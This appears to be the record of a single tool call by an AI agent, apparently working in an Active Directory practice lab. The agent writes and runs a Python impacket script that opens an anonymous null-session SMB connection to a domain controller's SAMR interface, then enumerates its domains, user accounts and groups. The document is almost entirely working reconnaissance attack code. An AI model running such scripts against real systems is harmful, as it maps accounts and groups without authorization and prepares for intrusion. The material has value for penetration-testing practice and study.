# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"打印 DC02 空会话 SAMR 域名枚举原始字段并尝试用户/组枚举","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cat \u003e /tmp/goad/samr3.py \u003c\u003c'PY'\nfrom impacket.dcerpc.v5 import transport, samr\nip='192.168.56.11'\nt=transport.SMBTransport(ip,445,r'\\samr','','','')\nd=t.get_dce_rpc(); d.connect(); d.bind(samr.MSRPC_UUID_SAMR)\nresp=samr.hSamrConnect5(d, '\\\\%s\\x00'%ip, samr.SAM_SERVER_ENUMERATE_DOMAINS | samr.SAM_SERVER_LOOKUP_DOMAIN)\nsh=resp['ServerHandle']\nprint('connect OK, handle:', sh['Data'] if 'Data' in sh else sh)\ndr=samr.hSamrEnumerateDomainsInSamServer(d, sh)\nprint('--- raw domain entries ---')\nfor dom in dr['Buffer']['Buffer']:\n    print(' keys:', list(dom.fields.keys()))\n    print('  Name=%r RelativeId=%r DomainSid=%r' % (dom['Name'], dom['RelativeId'], dom['DomainSid']))\nprint('--- try open by name lookup ---')\nfor dom in dr['Buffer']['Buffer']:\n    if dom['Name'].strip('\\x00') in ('Builtin','builtin'): continue\n    try:\n        r=samr.hSamrLookupDomainInSamServer(d, sh, dom['Name'])\n        sid=r['DomainId']\n        print(' lookup %r -\u003e %s' % (dom['Name'], sid.formatCanonical()))\n        dh=samr.hSamrOpenDomain(d, sh, domainId=sid)['DomainHandle']\n        print('  OpenDomain OK')\n        uh=samr.hSamrEnumerateUsersInDomain(d, dh, samr.USER_NORMAL_ACCOUNT)\n        users=[(u['Name'].rstrip('\\x00'), u['UserId']) for u in uh['Buffer']['Buffer']]\n        print('  users(%d): %s' % (len(users), ', '.join('%s(%d)'%u for u in users)))\n        gh=samr.hSamrEnumerateGroupsInDomain(d, dh)\n        print('  groups(%d): %s' % (len(gh['Buffer']['Buffer']), ', '.join(g['Name'].rstrip('\\x00') for g in gh['Buffer']['Buffer'])))\n    except Exception as e:\n        print('  ERR %s: %s' % (type(e).__name__, str(e)[:160]))\nPY\npython3 /tmp/goad/samr3.py 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography'","timeout":180},"identifier":"samr_raw_dc02"}
```

